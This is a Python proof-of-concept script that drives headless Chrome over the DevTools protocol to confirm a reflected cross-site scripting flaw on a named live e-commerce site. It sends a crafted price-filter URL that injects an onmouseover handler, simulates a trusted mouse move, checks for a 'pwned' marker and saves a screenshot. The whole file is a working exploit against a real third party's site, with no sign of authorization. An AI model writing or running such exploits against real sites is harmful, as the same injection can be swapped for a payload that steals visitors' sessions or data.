#!/usr/bin/env python3
"""Prove the reflected XSS runs, using a trusted mouse event in a real Chrome.

autofocus alone did not fire because the page already carries other autofocus
elements that win the race. So this drives Chrome over CDP: load the crafted
URL, scroll the injected price field into view, dispatch a real (trusted)
mouseMoved over its centre, then read the DOM marker the handler is supposed
to set. A screenshot is saved as visual evidence.
"""
import json
import os
import subprocess
import sys
import time
import urllib.request

from websocket import create_connection

PAYLOAD_URL = ('https://wondertech.ua/katalog/manufacturers/cooyee?'
               'extra_fields_sl[export_84][max]=11/2011"onmouseover='
               'document.body.dataset.pwned=1 x="')
ELEMENT_ID = "ch_slider_to_export_84"
PORT = 9222
PROFILE = "/tmp/cdp_xss_profile"


def start_chrome():
    subprocess.call(["rm", "-rf", PROFILE])
    return subprocess.Popen(
        ["google-chrome", "--headless=new", "--no-sandbox", "--disable-gpu",
         "--disable-dev-shm-usage", "--no-first-run", "--no-default-browser-check",
         "--remote-debugging-port=%d" % PORT, "--remote-allow-origins=*",
         "--user-data-dir=" + PROFILE, "--window-size=1400,1000", "about:blank"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def target_ws():
    for _ in range(40):
        try:
            with urllib.request.urlopen("http://127.0.0.1:%d/json" % PORT, timeout=2) as r:
                tabs = json.load(r)
            for t in tabs:
                if t.get("type") == "page" and t.get("webSocketDebuggerUrl"):
                    return t["webSocketDebuggerUrl"]
        except Exception:
            pass
        time.sleep(0.5)
    return None


class Cdp:
    def __init__(self, url):
        self.ws = create_connection(url, timeout=60)
        self.n = 0

    def cmd(self, method, params=None):
        self.n += 1
        mid = self.n
        self.ws.send(json.dumps({"id": mid, "method": method,
                                 "params": params or {}}))
        while True:
            msg = json.loads(self.ws.recv())
            if msg.get("id") == mid:
                if "error" in msg:
                    raise RuntimeError("%s -> %s" % (method, msg["error"]))
                return msg.get("result", {})

    def eval(self, expr):
        r = self.cmd("Runtime.evaluate", {"expression": expr,
                                          "returnByValue": True,
                                          "awaitPromise": True})
        return r.get("result", {}).get("value")


chrome = start_chrome()
try:
    ws_url = target_ws()
    if not ws_url:
        print("FAIL: devtools endpoint never came up")
        sys.exit(2)
    c = Cdp(ws_url)
    c.cmd("Page.enable")
    c.cmd("Runtime.enable")
    c.cmd("Page.navigate", {"url": PAYLOAD_URL})
    # wait for the document to be interactive
    for _ in range(60):
        state = c.eval("document.readyState")
        if state in ("interactive", "complete"):
            break
        time.sleep(0.5)
    time.sleep(2.0)

    print("url              : %s" % c.eval("location.href")[:120])
    print("injected attrs   : %s" % c.eval(
        "(function(){var e=document.getElementById('%s');"
        "return e? e.outerHTML.slice(0,260):'ELEMENT MISSING';})()" % ELEMENT_ID))
    print("marker before    : %r" % c.eval("document.body.dataset.pwned || null"))

    box = c.eval(
        "(function(){var e=document.getElementById('%s');if(!e)return null;"
        "e.scrollIntoView({block:'center'});"
        "var r=e.getBoundingClientRect();"
        "return JSON.stringify({x:Math.round(r.x+r.width/2),"
        "y:Math.round(r.y+r.height/2),w:r.width,h:r.height});})()" % ELEMENT_ID)
    if not box:
        print("FAIL: element not found for the mouse move")
        sys.exit(2)
    b = json.loads(box)
    print("element box      : %s" % box)
    time.sleep(0.5)

    c.cmd("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": b["x"] - 40,
                                       "y": b["y"] - 20, "button": "none"})
    time.sleep(0.2)
    c.cmd("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": b["x"],
                                       "y": b["y"], "button": "none"})
    time.sleep(1.0)

    marker = c.eval("document.body.dataset.pwned || null")
    print("marker after     : %r" % marker)

    shot = c.cmd("Page.captureScreenshot", {"format": "png"})
    import base64
    data = base64.b64decode(shot["data"])
    path = "/root/wt_cdp_xss.png"
    with open(path, "wb") as fh:
        fh.write(data)
    print("screenshot       : %s (%d bytes)" % (path, len(data)))

    if marker:
        print("\n=> CONFIRMED: a trusted mouse move over the injected field ran the handler")
        sys.exit(0)
    print("\n=> handler not triggered by the mouse move")
    sys.exit(1)
finally:
    chrome.terminate()
    try:
        chrome.wait(timeout=10)
    except Exception:
        chrome.kill()
